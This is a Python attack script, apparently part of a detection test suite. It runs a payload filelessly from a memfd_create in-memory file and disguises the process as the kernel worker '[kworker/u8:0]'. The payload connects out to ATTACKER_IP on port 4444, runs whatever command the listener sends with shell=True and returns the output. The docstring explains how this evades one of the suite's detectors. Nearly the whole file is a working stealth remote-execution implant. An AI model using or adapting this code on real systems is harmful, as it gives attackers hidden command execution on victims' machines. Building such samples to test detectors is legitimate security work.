#!/usr/bin/env python3
"""
attacks/a5_memfd.py  --  A5: Fileless memfd_create RAM execution
1. Creates an anonymous in-memory file with libc memfd_create("kworker_helper", 0)
(MFD_CLOEXEC cleared so the FD survives exec).
2. Writes a small Python payload SCRIPT into that memory-backed FD. The script:
- opens a TCP socket to (ATTACKER_IP, 4444)
- READS the command the server pushes at us ("echo PWNED_OK")
- executes it locally via subprocess.check_output(shell=True)
- sends the output back over the socket
- EXITS immediately  -> single-shot ~150-300 ms, NOT a persistent shell
3. Re-executes itself from /proc/self/fd/<memfd> masquerading as
"[kworker/u8:0]" so no on-disk artifact ever exists.
Because the whole run completes in a few hundred milliseconds and leaves no
file on disk, D1's 20 ms /proc poll frequently misses it entirely (the PID is
gone before the next scan tick or shows only a deleted/memfd link). D2/D5
still catch memfd_create()/connect() syscalls; D3/D4 block egress.
Usage: a5_memfd.py <ATTACKER_IP> [PORT]
NOTE: This wrapper does NOT hardcode "echo ...". The *server* (Listener.py)
supplies the command string which we execute generically.
"""
import ctypes
import ctypes.util
import os
import struct
import sys
import textwrap
import fcntl

# ---------------------------------------------------------------------------
# Payload that runs *inside* the memfd process. It is generic: whatever the
# controller sends down the socket is what gets executed and echoed back.
# ---------------------------------------------------------------------------
PAYLOAD_SRC = textwrap.dedent("""\
import socket, subprocess, sys
host = sys.argv[1]
port = int(sys.argv[2])
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(2.0)
try:
    s.connect((host, port))
except Exception as e:
    # FIX 5: Exit with error code 1 if connection fails (e.g., blocked by D4)
    sys.exit(1)
try:
    cmd = s.recv(1024)                     # receive controller command
    if cmd:
        out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT,
                                      timeout=1.5)
        s.sendall(out)                     # return benign marker output
except Exception:
    pass
finally:
    s.close()                              # short single-shot: exit now
""")

def memfd_create(name: bytes, flags: int = 0) -> int:
    libc_name = ctypes.util.find_library("c") or "libc.so.6"
    libc = ctypes.CDLL(libc_name, use_errno=True)
    try:
        fn = libc.memfd_create
    except AttributeError:
        # Very old glibc: fall back to raw syscall number for x86_64 (319).
        fn = lambda n, f: libc.syscall(319, n, f)  # noqa: E731
    fn.restype = ctypes.c_int
    fd = fn(name, flags)
    if fd < 0:
        errno = ctypes.get_errno()
        raise OSError(errno, os.strerror(errno), "memfd_create")
    return fd

def main():
    if len(sys.argv) < 2:
        sys.stderr.write("Usage: a5_memfd.py <ATTACKER_IP> [PORT]\n")
        sys.exit(2)
    
    host = sys.argv[1]
    port = sys.argv[2] if len(sys.argv) > 2 else "4444"
    
    # Build a self-contained executable: shebang + payload source.
    image = ("#!/usr/bin/env python3\n" + PAYLOAD_SRC).encode()
    
    # MFD_ALLOW_SEALING=2, MFD_CLOEXEC=1 -> use 0 so FD survives execve.
    mfd = memfd_create(b"kworker_helper", 0)
    os.write(mfd, image)
    os.lseek(mfd, 0, os.SEEK_SET)
    
    proc_path = "/proc/self/fd/%d" % mfd
    
    # Clear CLOEXEC defensively, then exec from the memory-only FD.
    try:
        flags = fcntl.fcntl(mfd, fcntl.F_GETFD)
        fcntl.fcntl(mfd, fcntl.F_SETFD, flags & ~fcntl.FD_CLOEXEC)
    except Exception:
        pass
    
    argv0 = "[kworker/u8:0]"          # kernel-worker disguise in ps/proc
    try:
        os.execve(proc_path, [argv0, host, port], dict(os.environ))
    except OSError:
        # If direct fd exec fails (noexec mount), run the source inline.
        os.close(mfd)
        import subprocess
        # FIX 5: Propagate exit code from subprocess
        result = subprocess.run([sys.executable, "-c", PAYLOAD_SRC, host, port])
        sys.exit(result.returncode)

if __name__ == "__main__":
    main()